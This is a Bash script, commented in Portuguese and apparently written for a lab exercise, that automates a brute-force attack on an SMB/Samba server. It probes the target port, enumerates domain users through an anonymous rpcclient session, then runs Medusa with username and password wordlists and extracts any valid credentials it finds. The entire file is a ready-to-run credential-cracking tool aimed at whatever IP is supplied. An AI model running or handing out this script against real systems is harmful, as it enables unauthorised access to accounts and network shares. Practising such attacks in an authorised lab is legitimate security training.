#!/bin/bash

################################################################################
# Script: Teste de Força Bruta em SMB com Medusa
# Descrição: Automatiza o ataque de força bruta contra um servidor SMB/Samba
# Uso: ./brute_force_smb.sh <target_ip> [porta]
# Exemplo: ./brute_force_smb.sh 192.168.56.102 445
################################################################################

# Cores para output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Validação de argumentos
if [ $# -lt 1 ]; then
    echo -e "${RED}[!] Uso: $0 <target_ip> [porta]${NC}"
    echo -e "${YELLOW}Exemplo: $0 192.168.56.102 445${NC}"
    exit 1
fi

TARGET_IP=$1
TARGET_PORT=${2:-445}
WORDLIST_USERS="wordlists/usernames.txt"
WORDLIST_PASS="wordlists/passwords.txt"
RESULTS_FILE="results/smb_results_$(date +%Y%m%d_%H%M%S).txt"

# Criar diretório de resultados
mkdir -p results

# Verificar se Medusa está instalado
if ! command -v medusa &> /dev/null; then
    echo -e "${RED}[!] Medusa não está instalado. Instale com: sudo apt-get install medusa${NC}"
    exit 1
fi

# Verificar se as wordlists existem
if [ ! -f "$WORDLIST_USERS" ]; then
    echo -e "${RED}[!] Arquivo de usuários não encontrado: $WORDLIST_USERS${NC}"
    exit 1
fi

if [ ! -f "$WORDLIST_PASS" ]; then
    echo -e "${RED}[!] Arquivo de senhas não encontrado: $WORDLIST_PASS${NC}"
    exit 1
fi

# Exibir informações do teste
echo -e "${BLUE}╔════════════════════════════════════════════════════════════╗${NC}"
echo -e "${BLUE}║          TESTE DE FORÇA BRUTA - SMB (Medusa)              ║${NC}"
echo -e "${BLUE}╚════════════════════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${YELLOW}[*] Alvo: ${NC}$TARGET_IP:$TARGET_PORT"
echo -e "${YELLOW}[*] Wordlist de Usuários: ${NC}$WORDLIST_USERS ($(wc -l < "$WORDLIST_USERS") entradas)"
echo -e "${YELLOW}[*] Wordlist de Senhas: ${NC}$WORDLIST_PASS ($(wc -l < "$WORDLIST_PASS") entradas)"
echo -e "${YELLOW}[*] Arquivo de Resultados: ${NC}$RESULTS_FILE"
echo ""

# Testar conectividade
echo -e "${YELLOW}[*] Testando conectividade...${NC}"
if ! timeout 3 bash -c "echo >/dev/tcp/$TARGET_IP/$TARGET_PORT" 2>/dev/null; then
    echo -e "${RED}[!] Não foi possível conectar a $TARGET_IP:$TARGET_PORT${NC}"
    echo -e "${YELLOW}[*] Tentando porta 139 (NetBIOS)...${NC}"
    TARGET_PORT=139
    if ! timeout 3 bash -c "echo >/dev/tcp/$TARGET_IP/$TARGET_PORT" 2>/dev/null; then
        echo -e "${RED}[!] Não foi possível conectar a $TARGET_IP:139${NC}"
        exit 1
    fi
fi
echo -e "${GREEN}[+] Conectividade OK${NC}"
echo ""

# Executar enumeração de usuários com nmblookup (opcional)
echo -e "${YELLOW}[*] Tentando enumerar usuários com rpcclient...${NC}"
if command -v rpcclient &> /dev/null; then
    rpcclient -U "" -N "$TARGET_IP" -c "enumdomusers" 2>/dev/null | tee -a "$RESULTS_FILE" || true
    echo ""
fi

# Executar Medusa
echo -e "${YELLOW}[*] Iniciando ataque de força bruta em SMB...${NC}"
echo -e "${YELLOW}[*] Timestamp: $(date)${NC}"
echo ""

medusa -h "$TARGET_IP" \
    -n "$TARGET_PORT" \
    -U "$WORDLIST_USERS" \
    -P "$WORDLIST_PASS" \
    -M smbnt \
    -f \
    -v | tee -a "$RESULTS_FILE"

# Verificar resultados
echo ""
echo -e "${BLUE}════════════════════════════════════════════════════════════${NC}"

if grep -q "\[+\]" "$RESULTS_FILE"; then
    echo -e "${GREEN}[+] CREDENCIAIS ENCONTRADAS!${NC}"
    echo ""
    grep "\[+\]" "$RESULTS_FILE"
else
    echo -e "${YELLOW}[*] Nenhuma credencial válida encontrada${NC}"
fi

echo ""
echo -e "${YELLOW}[*] Teste concluído. Resultados salvos em: $RESULTS_FILE${NC}"
echo -e "${BLUE}════════════════════════════════════════════════════════════${NC}"
